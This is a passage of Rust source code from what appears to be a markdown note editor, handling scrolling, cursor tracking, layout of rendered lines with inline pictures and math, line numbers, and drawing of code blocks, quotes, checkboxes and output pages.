    /// Lays out the note text from the first line of the view.
    fn build(&mut self, fonts: &mut FontSystem, editor: &Editor, shown: Shown<'_>) {
        let Shown {
            rows,
            path,
            rendered,
            outputs,
        } = shown;
        self.build_body(fonts, editor, rows, path, rendered, outputs);
    }

    /// Returns the top of each body row, relative to the first row.
    fn row_tops(&self) -> Vec<f32> {
        let mut tops: Vec<f32> = Vec::new();
        for run in self.pane.body.layout_runs() {
            if run.line_i >= tops.len() {
                tops.resize(run.line_i + 1, run.line_top);
            }
        }
        tops
    }

    /// Moves the view by `by` pixels, down if positive, within the note bounds.
    /// Returns the distance moved.
    fn shift(&mut self, fonts: &mut FontSystem, editor: &Editor, shown: Shown<'_>, by: f32) -> f32 {
        let last = editor.rope().len_lines() - 1;
        self.pane.lift += by;
        // `short` holds the distance that the view cannot move past the note
        // ends.
        let mut short = 0.0;
        for _ in 0..last + 8 {
            if self.pane.lift < 0.0 {
                if self.pane.top_line == 0 {
                    short = self.pane.lift;
                    self.pane.lift = 0.0;
                    break;
                }
                // Lay out from one screen higher to measure the lines above.
                let was = self.pane.top_line;
                self.pane.top_line = was.saturating_sub(shown.rows.max(1));
                self.build(fonts, editor, shown);
                let tops = self.row_tops();
                match self.row_of(was).and_then(|row| tops.get(row)) {
                    Some(down) => self.pane.lift += down,
                    None => {
                        self.pane.lift = 0.0;
                        break;
                    }
                }
                continue;
            }
            self.build(fonts, editor, shown);
            // Skip the lines that are fully above the view top.
            let tops = self.row_tops();
            let (mut passed, mut height) = (0, 0.0);
            while self.pane.top_line + passed < last {
                let next = self.row_of(self.pane.top_line + passed + 1);
                let Some(next) = next.and_then(|row| tops.get(row)) else {
                    break;
                };
                if *next > self.pane.lift + 0.01 {
                    break;
                }
                (passed, height) = (passed + 1, *next);
            }
            if passed > 0 {
                self.pane.top_line += passed;
                self.pane.lift -= height;
                continue;
            }
            // Do not scroll past the last line, but a last line taller than the
            // window scrolls to its end.
            if self.pane.top_line >= last {
                let runs = self.pane.body.layout_runs();
                let foot = runs
                    .map(|run| run.line_top + run.line_height)
                    .fold(0.0, f32::max);
                let most = (foot - self.body_height).max(0.0);
                if self.pane.lift > most {
                    short = self.pane.lift - most;
                    self.pane.lift = most;
                }
            }
            break;
        }
        self.pane.lift = self.pane.lift.max(0.0).round();
        by - short
    }

    /// Returns the scroll distance, in pixels down, that brings the cursor into
    /// view, or zero if visible. Returns `None` if the cursor line is not near
    /// the laid-out lines.
    fn out_of_view(
        &mut self,
        fonts: &mut FontSystem,
        editor: &Editor,
        shown: Shown<'_>,
        cursor_line: usize,
        cursor_byte: usize,
    ) -> Option<f32> {
        if cursor_line < self.pane.top_line {
            // Above the view: lay out from the cursor line to measure its
            // distance.
            let was = self.pane.top_line;
            if was - cursor_line > shown.rows {
                return None;
            }
            self.pane.top_line = cursor_line;
            self.build(fonts, editor, shown);
            let caret = self.caret(0, cursor_byte).map(|caret| caret.top);
            let tops = self.row_tops();
            let here = self.row_of(was).and_then(|row| tops.get(row)).copied();
            self.pane.top_line = was;
            return Some(caret? - (here? + self.pane.lift));
        }
        self.build(fonts, editor, shown);
        let caret = self
            .row_of(cursor_line)
            .and_then(|row| self.caret(row, cursor_byte))?;
        if caret.top < self.pane.lift {
            return Some(caret.top - self.pane.lift);
        }
        let mut foot = caret.top + caret.height;
        if let Some(room) = &self.pane.room {
            let rows = self
                .pane
                .body
                .layout_runs()
                .filter(|run| run.line_i == room.row);
            let under = rows.map(|run| run.line_top + run.line_height);
            foot = under.fold(foot, f32::max);
        }
        // The cursor row never goes off the top.
        let over = foot - (self.pane.lift + self.body_height);
        Some(over.min(caret.top - self.pane.lift).max(0.0))
    }

    /// Keeps the cursor on a line that is fully in view after a wheel scroll.
    /// If one row is taller than the window, the cursor and the view stay.
    fn take_cursor_along(&mut self, fonts: &mut FontSystem, editor: &mut Editor, shown: Shown<'_>) {
        self.build(fonts, editor, shown);
        let (top, foot) = (
            self.pane.lift - 0.5,
            self.pane.lift + self.body_height + 0.5,
        );
        // `spans` holds each laid-out note line, from the top of its first row
        // to the foot of its last row.
        let mut spans: Vec<(usize, f32, f32)> = Vec::new();
        for run in self.pane.body.layout_runs() {
            let end = run.line_top + run.line_height;
            let Some(line) = self.line_of(run.line_i) else {
                // A non-note row belongs to the line above, so the cursor never
                // stays on a line with a hidden picture.
                if let Some((_, _, foot)) = spans.last_mut() {
                    *foot = end;
                }
                continue;
            };
            match spans.last_mut() {
                Some((last, _, foot)) if *last == line => *foot = end,
                _ => spans.push((line, run.line_top, end)),
            }
        }
        let mut inside = spans
            .iter()
            .filter(|(_, from, to)| *from >= top && *to <= foot)
            .map(|(line, ..)| *line);
        match (inside.next(), inside.next_back()) {
            (Some(first), last) => {
                editor.keep_cursor_in_lines(first, last.unwrap_or(first));
                self.pane.adrift = None;
            }
            (None, _) => self.pane.adrift = Some((editor.cursor(), editor.revision())),
        }
    }

    /// Returns the body row of note line `line`.
    fn row_of(&self, line: usize) -> Option<usize> {
        let mut row = line.checked_sub(self.pane.top_line)?;
        for extra in &self.pane.extras {
            if *extra > row {
                break;
            }
            row += 1;
        }
        Some(row)
    }

    /// Returns the note line of a body row, or `None` for an extra row: a room
    /// or code output.
    fn line_of(&self, row: usize) -> Option<usize> {
        if self.pane.extras.binary_search(&row).is_ok() {
            return None;
        }
        let before = self
            .pane
            .extras
            .iter()
            .filter(|extra| **extra < row)
            .count();
        Some(self.pane.top_line + row - before)
    }

    /// Returns the row of the note line that a body row belongs to: extra rows
    /// belong to the line above.
    fn line_row(&self, row: usize) -> Option<usize> {
        (0..=row).rev().find(|row| self.line_of(*row).is_some())
    }

    /// Fills `body` with the document lines that can be visible. Markdown shows
    /// rendered, except the cursor line and the piece at the cursor.
    fn build_body(
        &mut self,
        fonts: &mut FontSystem,
        editor: &Editor,
        rows: usize,
        path: &str,
        rendered: bool,
        (outputs, outputs_version): (&[Output], u64),
    ) {
        let rope = editor.rope();
        let total = rope.len_lines();
        self.pane.top_line = self.pane.top_line.min(total - 1);
        let typst_note = path.ends_with(".typ");
        let rendered = rendered && !typst_note;
        let (cursor_line, cursor_col) = editor.line_col();
        let first = self.pane.top_line;
        let line_text = |line: usize| {
            rope.slice(line_start(rope, line)..line_end(rope, line))
                .to_string()
        };
        // Cursor motion along a line changes the body only if the line contains
        // math or an image.
        let here = line_text(cursor_line);
        let inline = (here.contains('$') || here.contains("![")).then_some(cursor_col);
        let key = BodyKey {
            path: path.to_owned(),
            revision: editor.revision(),
            top_line: self.pane.top_line,
            rows,
            width: self.pane.text_width as u32,
            scale: (self.scale * 100.0) as u32,
            rendered,
            inline,
            left: self.pane.body_left as u32,
            cursor_line,
            math: self.pane.math,
            numbers: self.numbers,
            pictures: self.renderer.generation(),
            outputs: outputs_version,
            pages: self.pages_version,
        };
        if self.pane.body_key.as_ref() == Some(&key) {
            return;
        }

        // The block of the first visible line depends on all lines above it, so
        // cache it.
        let block = match &self.pane.block_at_top {
            Some((cached_path, revision, top, block))
                if cached_path == path && *revision == key.revision && *top == first =>
            {
                *block
            }
            _ => {
                let mut block = Block::default();
                (0..first).for_each(|line| markdown::skip_line(&line_text(line), &mut block));
                self.pane.block_at_top = Some((path.to_owned(), key.revision, first, block));
                block
            }
        };

        let (font_px, line_px) = (self.font_px(), self.line_px());
        let (ascent, descent) = self.text_edges(fonts);
        let (shown_lines, under_cursor) = if typst_note {
            let last = (first + rows + 2).min(total);
            (
                (first..last)
                    .map(|line| typst_line(&line_text(line)))
                    .collect(),
                None,
            )
        } else {
            // A piece with a picture takes as many characters in its line as
            // its width needs.
            let cell = self.advance_em * font_px;
            let pictures = |typeset: &Typeset| {
                let picture = self.picture_of(typeset)?;
                Some((picture.width as f32 / cell).ceil().max(1.0) as usize)
            };
            let mut last = (first + rows + 2).min(total);
            loop {
                let shown = markdown::render(&markdown::Request {
                    line: &line_text,
                    total,
                    lines: first..last,
                    block,
                    rendered,
                    editing: (cursor_line, cursor_line),
                    cursor: (cursor_line, cursor_col),
                    pictures: &pictures,
                    columns: Some(((self.pane.text_width / cell).floor() as usize).max(12)),
                });
                // Lines collapsed into a picture take no room, so more lines
                // fit.
                let folded = shown
                    .lines
                    .iter()
                    .filter(|line| line.kind == LineKind::Collapsed)
                    .count();
                let wanted = (first + rows + 2 + folded).min(total);
                if wanted <= last {
                    break (shown.lines, shown.under_cursor);
                }
                last = wanted;
            }
        };

        // Build one buffer line per document line, so each line, also an empty
        // last line, has a cursor row.
        let family = self.font.clone();
        let attrs = Attrs::new().family(Family::Name(&family));
        let advance = self.advance_em;
        let mut lines: Vec<markdown::Line> = shown_lines;
        let mut buffer_lines = Vec::with_capacity(lines.len() + 1);
        for (offset, shown) in lines.iter_mut().enumerate() {
            let line = first + offset;
            let hide = rendered && line != cursor_line;
            let scale = match shown.kind {
                LineKind::Heading(1) => 1.7,
                LineKind::Heading(2) => 1.4,
                LineKind::Heading(3) => 1.2,
                LineKind::Heading(_) => 1.08,
                _ => 1.0,
            };
            // Rendered front matter fences take little room.
            let squeezed = hide && shown.kind == LineKind::FrontFence;
            if squeezed {
                shown.text = " ".to_owned();
                shown.spans.clear();
                shown.map = Some(vec![0]);
            }
            let mut metrics = match (squeezed, scale > 1.0) {
                (true, _) => Some(Metrics::new(2.0, (line_px * 0.3).round())),
                (false, true) => Some(Metrics::new(
                    snapped(font_px * scale, advance),
                    (font_px * scale * 1.5).round(),
                )),
                (false, false) => None,
            };
            match shown.kind {
                // A collapsed line belongs to the picture above it.
                LineKind::Collapsed => metrics = Some(Metrics::new(1.0, 1.0)),
                // The picture line is as tall as the picture, minus the height
                // of the collapsed lines after it.
                LineKind::Picture { collapsed } => {
                    let picture = shown
                        .embeds
                        .first()
                        .and_then(|embed| self.picture_of(&embed.piece));
                    let height = picture.map_or(line_px, |picture| picture.height as f32);
                    let room = height + (line_px * 0.6).round() - collapsed as f32;
                    metrics = Some(Metrics::new(font_px, room.max(1.0)));
                }
                // Inline math can be taller than the text.
                _ => {
                    let (above, below) = (ascent * scale, descent * scale);
                    let mut over = 0.0f32;
                    for embed in shown.embeds.iter().filter(|embed| embed.shown.is_some()) {
                        if let Some(picture) = self.picture_of(&embed.piece) {
                            let height = picture.height as f32;
                            let baseline =
                                picture.baseline.unwrap_or((height + above - below) / 2.0);
                            over = over.max(baseline - above).max(height - baseline - below);
                        }
                    }
                    let natural = metrics.map_or(line_px, |metrics| metrics.line_height);
                    let needed = (above + below + 2.0 * over + 2.0 * self.scale).ceil();
                    if needed > natural {
                        metrics = Some(Metrics::new(snapped(font_px * scale, advance), needed));
                    }
                }
            }

            let base = match metrics {
                Some(metrics) => attrs.clone().metrics(metrics),
                None => attrs.clone(),
            };
            let mut styles = AttrsList::new(&base);
            for span in &shown.spans {
                let mut style = base
                    .clone()
                    .color(to_color(self.theme.tone(span.style.tone)));
                if span.style.bold {
                    style = style.weight(Weight::BOLD);
                }
                if span.style.italic {
                    style = style.style(Style::Italic);
                }
                styles.add_span(span.range.clone(), &style);
            }
            // In a table, set each two-column character at the size that makes
            // it exactly two columns wide.
            let table = shown.kind == LineKind::Table;
            if table {
                let two = 2.0 * advance * font_px * scale;
                let line_height = metrics.map_or(line_px, |metrics| metrics.line_height);
                let doubles: Vec<(usize, char)> = (shown.text.char_indices())
                    .filter(|(_, c)| markdown::columns_of(*c) == 2)
                    .collect();
                for (at, c) in doubles {
                    let wide = self.wide_of(fonts, c);
                    if wide <= 0.0 {
                        continue;
                    }
                    let was = AttrsOwned::new(&styles.get_span(at));
                    let fitted = Metrics::new(two / wide, line_height);
                    styles.add_span(at..at + c.len_utf8(), &was.as_attrs().metrics(fitted));
                }
            }
            // Picture room is invisible unbreakable characters, with the last
            // one narrowed to the exact picture width, except in tables.
            let mut text = shown.text.clone();
            if !matches!(shown.kind, LineKind::Picture { .. }) {
                let cell = advance * font_px * scale;
                let line_height = metrics.map_or(line_px, |metrics| metrics.line_height);
                let unseen = base.clone().color(glyphon::Color::rgba(0, 0, 0, 0));
                let space = '\u{a0}'.len_utf8();
                for embed in &shown.embeds {
                    let Some(room) = &embed.shown else {
                        continue;
                    };
                    let spaces = room.len() / space;
                    if text.get(room.clone()) == Some("\u{a0}".repeat(spaces).as_str()) {
                        text.replace_range(room.clone(), &ROOM.to_string().repeat(spaces));
                        styles.add_span(room.clone(), &unseen);
                    }
                    let Some(picture) = self.picture_of(&embed.piece) else {
                        continue;
                    };
                    let rest = picture.width as f32 - (spaces as f32 - 1.0) * cell;
                    if rest > 0.0 && rest < cell && !table {
                        let narrow =
                            Metrics::new((font_px * scale * rest / cell).max(0.5), line_height);
                        let last = unseen.clone().metrics(narrow);
                        styles.add_span(room.end - space..room.end, &last);
                    }
                }
            }
            buffer_lines.push(BufferLine::new(
                text,
                LineEnding::Lf,
                styles,
                Shaping::Advanced,
            ));
        }

        // `Added` holds extra rows with the row they precede, a room flag, and
        // an optional page of output.
        type Added = (usize, bool, Vec<Row>, Option<(String, u64)>);
        let mut added: Vec<Added> = Vec::new();

        // Code output that is only shown goes under its block.
        for output in outputs {
            let under = output.after.checked_sub(first);
            let Some(under) = under.filter(|row| *row < lines.len()) else {
                continue;
            };
            let ink = to_color(self.theme.tone(Tone::Quote));
            let mut under_block = Vec::new();
            for text in output.preview_lines() {
                let text = if text.is_empty() {
                    " ".to_owned()
                } else {
                    text
                };
                let styles = AttrsList::new(&attrs.clone().color(ink));
                let buffer =
                    BufferLine::new(text.clone(), LineEnding::Lf, styles, Shaping::Advanced);
                under_block.push((printed_line(text), buffer));
            }
            for picture in &output.pictures {
                let piece = Typeset::Image(picture.clone());
                let height = self
                    .picture_of(&piece)
                    .map_or(line_px, |picture| picture.height as f32);
                let tall = Metrics::new(font_px, height + (line_px * 0.6).round());
                let styles = AttrsList::new(&attrs.clone().metrics(tall));
                let buffer = BufferLine::new(" ", LineEnding::Lf, styles, Shaping::Advanced);
                under_block.push((picture_line(piece), buffer));
            }
            // A page of output gets a room row of its reported height, and the
            // web view draws the page there.
            if let Some((page, _)) = &output.page {
                let said = self.page_heights.get(&(page.clone(), self.pane.side));
                let room = web::room_height(said.copied(), self.scale, self.body_height, line_px);
                let tall = Metrics::new(1.0, room + 2.0 * self.page_gap());
                let styles = AttrsList::new(&attrs.clone().metrics(tall));
                let buffer = BufferLine::new(" ", LineEnding::Lf, styles, Shaping::Advanced);
                under_block.push((room_line(), buffer));
            }
            added.push((under + 1, false, under_block, output.page.clone()));
        }

        // The picture of the piece at the cursor gets its own row below the
        // piece, where it covers no text.
        self.pane.room = None;
        if let Some((typeset, first_line, last_line)) = under_cursor
            && let Some(above) = last_line
                .checked_sub(first)
                .filter(|row| *row < lines.len())
        {
            // Key the piece by its start, which edits do not change, to keep
            // its last picture during a render.
            let starts = cursor_line
                .checked_sub(first)
                .and_then(|row| lines.get(row))
                .and_then(|line| {
                    let holds = |embed: &&markdown::Embed| {
                        (embed.source.start..=embed.source.end).contains(&cursor_col)
                    };
                    line.embeds.iter().find(holds)
                })
                .map_or(usize::MAX, |embed| embed.source.start);
            let which = (path.to_owned(), first_line, starts);
            let inner = (8.0 * self.scale).round();
            let (picture, why) = match self.renderer.piece(&self.piece(&typeset), &self.look()) {
                Some(Outcome::Picture(picture)) => {
                    self.pane.last_preview = Some((which, picture.clone()));
                    (Some(picture), None)
                }
                Some(Outcome::Failed(why)) => (None, Some((why.to_string(), self.theme.warning))),
                // A package fetch is not an error.
                Some(Outcome::Fetching(package)) => {
                    (None, Some((fetching(&package), self.theme.dim)))
                }
                None => {
                    let last = self
                        .pane
                        .last_preview
                        .as_ref()
                        .filter(|(of, _)| *of == which);
                    (last.map(|(_, picture)| picture.clone()), None)
                }
            };
            let message = why.map(|(why, ink)| {
                let small = Metrics::new(self.small_px(), self.small_line_px());
                let spans = [(0..why.len(), ink)];
                let mut buffer = Buffer::new(fonts, small);
                let width = Some(self.pane.text_width - 2.0 * inner);
                let line = styled_line(why, &attrs, &spans);
                set_lines(
                    &mut buffer,
                    fonts,
                    small,
                    width,
                    Wrap::WordOrGlyph,
                    vec![line],
                );
                // Its position is set after the row is placed.
                (
                    buffer,
                    Placed {
                        x: 0.0,
                        y: 0.0,
                        clip: [0.0; 4],
                    },
                )
            });
            let content = match (&picture, &message) {
                (Some(picture), _) => Some(picture.height as f32),
                (None, Some((buffer, _))) => {
                    Some(buffer.layout_runs().map(|run| run.line_height).sum())
                }
                (None, None) => None,
            };
            if let Some(content) = content {
                let height = (content + 2.0 * inner + (line_px * 0.4).round()).ceil();
                let row = above + 1;
                let styles = AttrsList::new(&attrs.clone().metrics(Metrics::new(1.0, height)));
                let blank = BufferLine::new(" ", LineEnding::Lf, styles, Shaping::Advanced);
                added.push((row, true, vec![(room_line(), blank)], None));
                let centred = matches!(typeset, Typeset::Display(_));
                self.pane.room = Some(Room {
                    row,
                    picture,
                    message,
                    centred,
                });
            }
        }

        // Insert the extra rows among the lines and record their row indices.
        self.pane.extras.clear();
        self.pane.pages.clear();
        if !added.is_empty() {
            added.sort_by_key(|(before, room, ..)| (*before, !*room));
            let rows_added = added.iter().map(|(_, _, rows, _)| rows.len());
            let count = lines.len() + rows_added.sum::<usize>();
            let mut all_lines = Vec::with_capacity(count);
            let mut all_buffers = Vec::with_capacity(count);
            let mut added = added.into_iter().peekable();
            let originals = lines.into_iter().zip(buffer_lines).map(Some).chain([None]);
            for (index, original) in originals.enumerate() {
                while let Some((_, is_room, rows, page)) =
                    added.next_if(|(before, ..)| *before <= index)
                {
                    if let (true, Some(room)) = (is_room, self.pane.room.as_mut()) {
                        room.row = all_lines.len();
                    }
                    for (line, buffer) in rows {
                        self.pane.extras.push(all_lines.len());
                        all_lines.push(line);
                        all_buffers.push(buffer);
                    }
                    // The page room is the last row of its block.
                    if let Some((page, run)) = page {
                        self.pane.pages.push((all_lines.len() - 1, page, run));
                    }
                }
                if let Some((line, buffer)) = original {
                    all_lines.push(line);
                    all_buffers.push(buffer);
                }
            }
            lines = all_lines;
            buffer_lines = all_buffers;
        }
        self.pane.lines = lines;

        let metrics = Metrics::new(font_px, line_px);
        set_body_lines(
            &mut self.pane.body,
            fonts,
            metrics,
            Some(self.pane.text_width),
            Wrap::WordOrGlyph,
            buffer_lines,
        );
        self.number_lines(fonts, written_lines(rope), cursor_line, (ascent, descent));
        self.pane.body_key = Some(key);
    }

    /// Lays out the line numbers of `body`, each beside the first row of its
    /// line. `written` is the line count of the note.
    fn number_lines(
        &mut self,
        fonts: &mut FontSystem,
        written: usize,
        cursor_line: usize,
        edges: (f32, f32),
    ) {
        self.pane.gutter.clear();
        if self.numbers == Numbers::Off {
            return;
        }
        let small_px = self.number_px();
        let small_line = (small_px * 1.4).round();
        // `baseline` is the offset from the number top to its baseline, to
        // align it with the text baseline.
        let shrink = small_px / self.font_px();
        let (ascent, descent) = (edges.0 * shrink, edges.1 * shrink);
        let baseline = (small_line - ascent - descent) / 2.0 + ascent;

        let mut numbers = Vec::new();
        let mut done = None;
        for run in self.pane.body.layout_runs() {
            if done == Some(run.line_i) {
                continue;
            }
            done = Some(run.line_i);
            let (Some(shown), Some(line)) =
                (self.pane.lines.get(run.line_i), self.line_of(run.line_i))
            else {
                continue;
            };
            // Collapsed lines and the empty line after the last line break get
            // no number.
            let folded = shown.kind == LineKind::Collapsed
                || (shown.kind == LineKind::FrontFence && shown.map.is_some());
            if folded || line >= written {
                continue;
            }
            let here = line == cursor_line;
            let text = match self.numbers {
                Numbers::Relative if !here => line.abs_diff(cursor_line).to_string(),
                _ => (line + 1).to_string(),
            };
            // A line without glyphs gets its baseline at mid-height, so its
            // number aligns with text on that line.
            let line_y = match run.glyphs.is_empty() {
                true => run.line_top + (run.line_height - (edges.0 + edges.1)) / 2.0 + edges.0,
                false => run.line_y,
            };
            let top = match shown.kind {
                LineKind::Picture { .. } => run.line_top + (self.line_px() - small_line) / 2.0,
                _ => line_y - baseline,
            };
            numbers.push((text, here, top));
        }

        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let metrics = Metrics::new(small_px, small_line);
        let cell = ADVANCE_EM * small_px;
        for (text, here, top) in numbers {
            let color = if here {
                self.theme.text
            } else {
                self.theme.dim
            };
            let width = text.len() as f32 * cell;
            let spans = [(0..text.len(), color)];
            let mut buffer = Buffer::new(fonts, metrics);
            let line = styled_line(text, &attrs, &spans);
            set_lines(&mut buffer, fonts, metrics, None, Wrap::None, vec![line]);
            // Align numbers right, a little to the left of the text.
            self.pane
                .gutter
                .push((buffer, (cell * 1.5).round() + width, top.round()));
        }
    }

    /// Returns the word count of the note, cached by path and revision.
    fn word_count(&mut self, editor: &Editor, path: &str) -> usize {
        let revision = editor.revision();
        if let Some((counted, at, words)) = &self.counted
            && counted == path
            && *at == revision
        {
            return *words;
        }
        let (mut words, mut inside) = (0, false);
        for c in editor.rope().chars() {
            let part = !c.is_whitespace();
            words += usize::from(part && !inside);
            inside = part;
        }
        self.counted = Some((path.to_owned(), revision, words));
        words
    }

    /// Draws the items around rendered text: code backgrounds, quote bars,
    /// rules, label chips, checkboxes and piece pictures.
    fn decorate(&mut self) {
        let (left, top) = (self.pane.body_left, self.text_top());
        let scale = self.scale;
        let margin = (10.0 * scale).round();
        let clip = self.body_clip();
        let edges = self
            .edges
            .map_or((0.0, 0.0), |(_, ascent, descent)| (ascent, descent));
        let mut room_at = None;
        self.late_quads.clear();
        // Clip pictures to the text width plus a small margin.
        let clip = [
            clip[0],
            clip[1],
            clip[2].min(left + self.pane.text_width + margin),
            clip[3],
        ];
        for run in self.pane.body.layout_runs() {
            let Some(line) = self.pane.lines.get(run.line_i) else {
                continue;
            };
            if self
                .pane
                .room
                .as_ref()
                .is_some_and(|room| room.row == run.line_i)
            {
                room_at = Some((run.line_top, run.line_height));
                continue;
            }
            let rendered = line.map.is_some();
            let (y, h) = (top + run.line_top, run.line_height);
            let across = |color: Rgba, y: f32, h: f32| Quad {
                x: left - margin,
                y,
                w: self.pane.text_width + 2.0 * margin,
                h,
                color,
            };
            match line.kind {
                LineKind::Code | LineKind::Fence => {
                    self.quads.push(across(self.theme.code_background, y, h))
                }
                // Mark code output with a rule along its side, not a box like
                // code.
                LineKind::Printed => {
                    self.quads.push(Quad {
                        x: left - margin,
                        y,
                        w: (2.0 * scale).round(),
                        h,
                        color: self.theme.rule,
                    });
                }
                LineKind::Quote if rendered => {
                    // The quote bar is in the margin, clear of later wrapped
                    // rows.
                    let w = (3.0 * scale).round();
                    self.quads.push(Quad {
                        x: left - margin,
                        y,
                        w,
                        h,
                        color: self.theme.rule,
                    });
                }
                LineKind::Rule if rendered => {
                    let thickness = scale.round().max(1.0);
                    self.quads.push(Quad {
                        x: left,
                        y: (y + h / 2.0).round(),
                        w: self.pane.text_width,
                        h: thickness,
                        color: self.theme.rule,
                    });
                }
                _ => {}
            }

            let extent = |bytes: &Range<usize>| -> Option<(f32, f32)> {
                let mut glyphs = run
                    .glyphs
                    .iter()
                    .filter(|g| g.start >= bytes.start && g.end <= bytes.end);
                let first = glyphs.next()?;
                let (l, r) = glyphs.fold((first.x, first.x + first.w), |(l, r), g| {
                    (l.min(g.x), r.max(g.x + g.w))
                });
                Some((l, r - l))
            };
            for embed in &line.embeds {
                let Some(room) = &embed.shown else { continue };
                let Some(picture) = self.picture_of(&embed.piece) else {
                    continue;
                };
                let (pw, ph) = (picture.width as f32, picture.height as f32);
                let (x, y) = match line.kind {
                    // A block picture: display math centred in the column,
                    // other pictures at the left edge.
                    LineKind::Picture { .. } => {
                        let centred = matches!(embed.piece, Typeset::Display(_));
                        let across = if centred {
                            ((self.pane.text_width - pw) / 2.0).max(0.0)
                        } else {
                            0.0
                        };
                        (left + across, y + (h - ph) / 2.0)
                    }
                    // An inline picture draws once on the text baseline, on the
                    // row where its room starts.
                    _ => {
                        let starts = |g: &&glyphon::LayoutGlyph| g.start == room.start;
                        let Some(first) = run.glyphs.iter().find(starts) else {
                            continue;
                        };
                        let Some((x, w)) = extent(room) else { continue };
                        let whole = run.glyphs.iter().any(|g| g.end == room.end);
                        let across = match whole {
                            true => x + (w - pw) / 2.0,
                            false => first.x,
                        };
                        let baseline = picture.baseline.unwrap_or((ph + edges.0 - edges.1) / 2.0);
                        (left + across, top + run.line_y - baseline)
                    }
                };
                self.images.push(Image {
                    picture,
                    x: x.round(),
                    y: y.round(),
                    clip,
                });
            }

            let inset = (h * 0.12).round();
            for bytes in &line.code {
                if let Some((x, w)) = extent(bytes) {
                    self.quads.push(Quad {
                        x: left + x - 2.0 * scale,
                        y: y + inset,
                        w: w + 4.0 * scale,
                        h: h - 2.0 * inset,
                        color: self.theme.code_background,
                    });
                }
            }
            for (bytes, color) in &line.labels {
                if let Some((x, w)) = extent(bytes) {
                    let pad = if line.kind == LineKind::FrontLabels && rendered {
                        0.0
                    } else {
                        3.0 * scale
                    };
                    round_quad(
                        &mut self.quads,
                        &mut self.rounds,
                        Quad {
                            x: left + x - pad,
                            y: y + inset,
                            w: w + 2.0 * pad,
                            h: h - 2.0 * inset,
                            color: self.theme.labels[*color as usize % self.theme.labels.len()].1,
                        },
                        (4.0 * scale).round(),
                    );
                }
            }
            // Draw the strikethrough at the middle of the lowercase letters.
            for bytes in &line.struck {
                if let Some((x, w)) = extent(bytes) {
                    let thick = scale.round().max(1.0);
                    self.quads.push(Quad {
                        x: left + x,
                        y: (top + run.line_y - edges.0 * 0.3).round(),
                        w,
                        h: thick,
                        color: self.theme.dim,
                    });
                }
            }
            if let (Some(bytes), LineKind::Task { checked }) = (&line.checkbox, line.kind)
                && let Some((x, w)) = extent(bytes)
            {
                // Draw a square outline box, filled when the task is done.
                let size = (h.min(self.line_px()) * 0.5).min(w).round();
                let (bx, by) = (
                    (left + x + (w - size) / 2.0).round(),
                    (y + (h - size) / 2.0).round(),
                );
                let stroke = (1.5 * scale).round().max(1.0);
                let outline = if checked {
                    self.theme.accent
                } else {
                    self.theme.dim
                };
                self.late_quads.push(Quad {
                    x: bx,
                    y: by,
                    w: size,
                    h: size,
                    color: outline,
                });
                self.late_quads.push(Quad {
                    x: bx + stroke,
                    y: by + stroke,
                    w: size - 2.0 * stroke,
                    h: size - 2.0 * stroke,
                    color: self.theme.background,
                });
                if checked {
                    let gap = stroke * 2.0;
                    self.late_quads.push(Quad {
                        x: bx + gap,
                        y: by + gap,
                        w: size - 2.0 * gap,
                        h: size - 2.0 * gap,
                        color: self.theme.accent,
                    });
                }
            }
        }
        self.fill_room(room_at);
    }

    /// Returns the clear space above and below a page of output in its row.
    fn page_gap(&self) -> f32 {
        (self.line_px() * 0.3).round()
    }

    /// Reports the page rooms of this pane to [`Ui::pages`] and marks each
    /// room. The room is the only visible part of a page that is out of view or
    /// not ready.
    fn place_pages(&mut self, note: &str, keys: bool) {
        if self.pane.pages.is_empty() {
            return;
        }
        let (left, top) = (self.pane.body_left, self.text_top());
        let (clip, gap) = (self.body_clip(), self.page_gap());
        // The room is as wide as a code block: the text width plus the block
        // margin on each side.
        let margin = (10.0 * self.scale).round();
        let mut rooms: Vec<(String, u64, Rect)> = Vec::new();
        for run in self.pane.body.layout_runs() {
            let of = |(row, ..): &&(usize, String, u64)| *row == run.line_i;
            let Some((_, page, made)) = self.pane.pages.iter().find(of) else {
                continue;
            };
            let room = [
                left - margin,
                top + run.line_top + gap,
                left + self.pane.text_width + margin,
                top + run.line_top + run.line_height - gap,
            ];
            rooms.push((page.clone(), *made, room));
        }
        for (page, run, room) in rooms {
            if let Some(quad) = clipped_quad(room, clip) {
                let color = self.theme.code_background;
                let radius = (4.0 * self.scale).round();
                round_quad(
                    &mut self.quads,
                    &mut self.rounds,
                    Quad { color, ..quad },
                    radius,
                );
            }
            let said = self.page_heights.get(&(page.clone(), self.pane.side));
            let scrolls = web::scrolls(said.copied(), self.scale, room[3] - room[1]);
            self.pages.places.push(web::Place {
                note: note.to_owned(),
                page,
                run,
                pane: self.pane.side,
                keys,
                room,
                clip,
                scrolls,
            });
        }
    }

    /// Returns the page-of-output state of the last layout: positions of
    /// visible pages and the items above them.
    pub fn pages(&self) -> &web::Frame {
        &self.pages
    }

    /// Stores the height of a page of output in a pane, in page pixels, for the
    /// next layout. Returns true if the height changed.
    pub fn set_page_height(&mut self, page: &str, pane: usize, tall: f32) -> bool {
        let was = self.page_heights.insert((page.to_owned(), pane), tall);
        let news = was != Some(tall);
        if news {
            self.pages_version += 1;
        }
        news
    }

    /// Returns the default look of a page of output: a note code block, in the
    /// note colours and text size.
    pub fn page_look(&self) -> web::Look {
        let theme = &self.theme;
        let plain = |Rgba(red, green, blue, _): Rgba| [red, green, blue];
        web::Look {
            light: self.is_light(),
            background: plain(theme.code_background),
            text: plain(theme.text),
            accent: plain(theme.accent),
            rule: plain(theme.rule),
            band: plain(mixed(theme.code_background, theme.text, 0.06)),
            size: self.font_size,
        }
    }

    /// Draws the content of the room under the edited piece: its picture or the
    /// reason for none, on a panel. `at` is the top and height of the row.
    fn fill_room(&mut self, at: Option<(f32, f32)>) {
        let clip = self.body_clip();
        let text_top = self.text_top();
        let (Some(room), Some((row_top, row_height))) = (self.pane.room.as_mut(), at) else {
            return;
        };
        let scale = self.scale;
        let inner = (8.0 * scale).round();
        let border = scale.round().max(1.0);
        let content = match (&room.picture, &room.message) {
            (Some(picture), _) => (picture.width as f32, picture.height as f32),
            (None, Some((buffer, _))) => {
                let mut size = (0.0f32, 0.0f32);
                for run in buffer.layout_runs() {
                    size = (size.0.max(run.line_w), size.1 + run.line_height);
                }
                size
            }
            (None, None) => return,
        };
        let (w, h) = (
            (content.0 + 2.0 * inner).min(self.pane.text_width),
            content.1 + 2.0 * inner,
        );
        let across = if room.centred {
            ((self.pane.text_width - w) / 2.0).max(0.0)
        } else {
            0.0
        };
